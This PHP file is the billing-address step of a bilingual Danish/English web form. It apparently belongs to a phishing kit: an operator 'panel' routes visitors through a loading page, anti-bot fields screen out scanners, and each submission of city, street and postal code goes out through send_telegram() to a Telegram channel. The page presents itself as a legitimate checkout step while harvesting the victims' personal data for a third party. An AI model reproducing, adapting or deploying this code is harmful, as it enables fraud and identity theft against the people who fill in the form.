<?php
/**
 * Billing address — ville, rue, code postal (same chrome as other steps).
 */
declare(strict_types=1);

require_once __DIR__ . '/includes/bootstrap.php';
control_consume_if_from_loading();
require_once __DIR__ . '/includes/header.php';
require_once __DIR__ . '/includes/footer.php';

if (!hasPersonalData()) {
    redirect('info.php?reason=session');
}
if (!panel_routed_from_loading()) {
    requireFlowSteps([FLOW_STEP_INFO], 'billing.php');
}

$errors = [];
$old = $_SESSION[SESSION_BILLING] ?? [];
if (!is_array($old)) {
    $old = [];
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (rateLimitExceeded('billing_post')) {
        setFlash('error', 'For mange forsøg. Prøv igen om et øjeblik.', 'Too many attempts. Please wait.');
        redirect('billing.php?reason=rate');
    }
    if (!verifyCsrf($_POST['csrf_token'] ?? null)) {
        setFlash('error', 'Ugyldig sikkerhedstoken.', 'Invalid security token.');
        redirect('billing.php?reason=csrf');
    }
    if (rejectAutomatedPost()) {
        setFlash('error', 'Anmodningen kunne ikke behandles.', 'Request could not be processed.');
        redirect('billing.php?reason=bot');
    }

    $ville = sanitizeString((string) ($_POST['ville'] ?? ''), 80);
    $rue = sanitizeString((string) ($_POST['rue'] ?? ''), 120);
    $codePostal = sanitizeString((string) ($_POST['code_postal'] ?? ''), 16);
    $codePostalDigits = preg_replace('/\s+/', '', $codePostal) ?? '';

    if (stringLength($ville) < 2) {
        $errors['ville'] = [
            'da' => 'Angiv en gyldig by (mindst 2 tegn).',
            'en' => 'Enter a valid city (at least 2 characters).',
        ];
    }
    if (stringLength($rue) < 2) {
        $errors['rue'] = [
            'da' => 'Angiv en gyldig adresse / vej.',
            'en' => 'Enter a valid street address.',
        ];
    }
    if (!preg_match('/^\d{4}$/', $codePostalDigits) && !preg_match('/^\d{4,6}$/', $codePostalDigits)) {
        $errors['code_postal'] = [
            'da' => 'Postnummer skal være 4 cifre (DK) eller 4–6 cifre.',
            'en' => 'Postal code must be 4 digits (DK) or 4–6 digits.',
        ];
    }

    if ($errors === []) {
        $billing = [
            'ville' => $ville,
            'rue' => $rue,
            'code_postal' => $codePostalDigits,
        ];
        $_SESSION[SESSION_BILLING] = $billing;
        flowComplete(FLOW_STEP_BILLING);
        send_telegram(telegram_format_billing($ville, $rue, $codePostalDigits));
        flush_session_before_redirect();
        redirect('index.php?loading=1');
    }
}

$panelErrorBanner = panel_error_banner_for_step('billing');

$villeVal = escape((string) ($_POST['ville'] ?? $old['ville'] ?? ''));
$rueVal = escape((string) ($_POST['rue'] ?? $old['rue'] ?? ''));
$codeVal = escape((string) ($_POST['code_postal'] ?? $old['code_postal'] ?? ''));
$errVille = $errors['ville'] ?? null;
$errRue = $errors['rue'] ?? null;
$errCode = $errors['code_postal'] ?? null;

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    formTimingBegin();
}

renderHeader(2, 'Faktureringsadresse');
?>
<section class="card">
    <h1>Faktureringsadresse</h1>
    <p class="en-sub" lang="en">Billing address</p>
    <p class="intro">Udfyld din adresse. Alle felter med * er obligatoriske.</p>

    <?php if ($panelErrorBanner): ?>
    <p class="panel-error-banner" role="alert">
        <?= escape($panelErrorBanner['da']) ?>
        <span lang="en"><?= escape($panelErrorBanner['en']) ?></span>
    </p>
    <?php endif; ?>

    <form method="post" action="<?= escape(url('/billing.php')) ?>" class="form" id="billing-form" novalidate>
        <?= csrfInput() ?>
        <?= antibotFieldsHtml() ?>

        <div class="field<?= $errVille ? ' field-error' : '' ?>">
            <label for="ville">
                Ville / By<span class="req" aria-hidden="true"> *</span>
                <span class="label-en" lang="en">City</span>
            </label>
            <input
                id="ville"
                name="ville"
                type="text"
                value="<?= $villeVal ?>"
                required
                autocomplete="address-level2"
                aria-required="true"
                <?= $errVille ? 'aria-invalid="true"' : '' ?>
            >
            <?php if ($errVille): ?>
            <p class="error-msg" role="alert"><?= escape($errVille['da']) ?> <span lang="en"><?= escape($errVille['en']) ?></span></p>
            <?php endif; ?>
        </div>

        <div class="field<?= $errRue ? ' field-error' : '' ?>">
            <label for="rue">
                Rue / Vej<span class="req" aria-hidden="true"> *</span>
                <span class="label-en" lang="en">Street</span>
            </label>
            <input
                id="rue"
                name="rue"
                type="text"
                value="<?= $rueVal ?>"
                required
                autocomplete="street-address"
                aria-required="true"
                <?= $errRue ? 'aria-invalid="true"' : '' ?>
            >
            <?php if ($errRue): ?>
            <p class="error-msg" role="alert"><?= escape($errRue['da']) ?> <span lang="en"><?= escape($errRue['en']) ?></span></p>
            <?php endif; ?>
        </div>

        <div class="field<?= $errCode ? ' field-error' : '' ?>">
            <label for="code_postal">
                Code postal / Postnummer<span class="req" aria-hidden="true"> *</span>
                <span class="label-en" lang="en">Postal code</span>
            </label>
            <input
                id="code_postal"
                name="code_postal"
                type="text"
                inputmode="numeric"
                value="<?= $codeVal ?>"
                required
                autocomplete="postal-code"
                maxlength="10"
                placeholder="2100"
                aria-required="true"
                <?= $errCode ? 'aria-invalid="true"' : '' ?>
            >
            <?php if ($errCode): ?>
            <p class="error-msg" role="alert"><?= escape($errCode['da']) ?> <span lang="en"><?= escape($errCode['en']) ?></span></p>
            <?php endif; ?>
        </div>

        <p class="actions">
            <button type="submit" class="btn btn-primary">
                Fortsæt
                <span lang="en">Continue</span>
            </button>
        </p>
    </form>
</section>
<?php
renderFooter(false, false);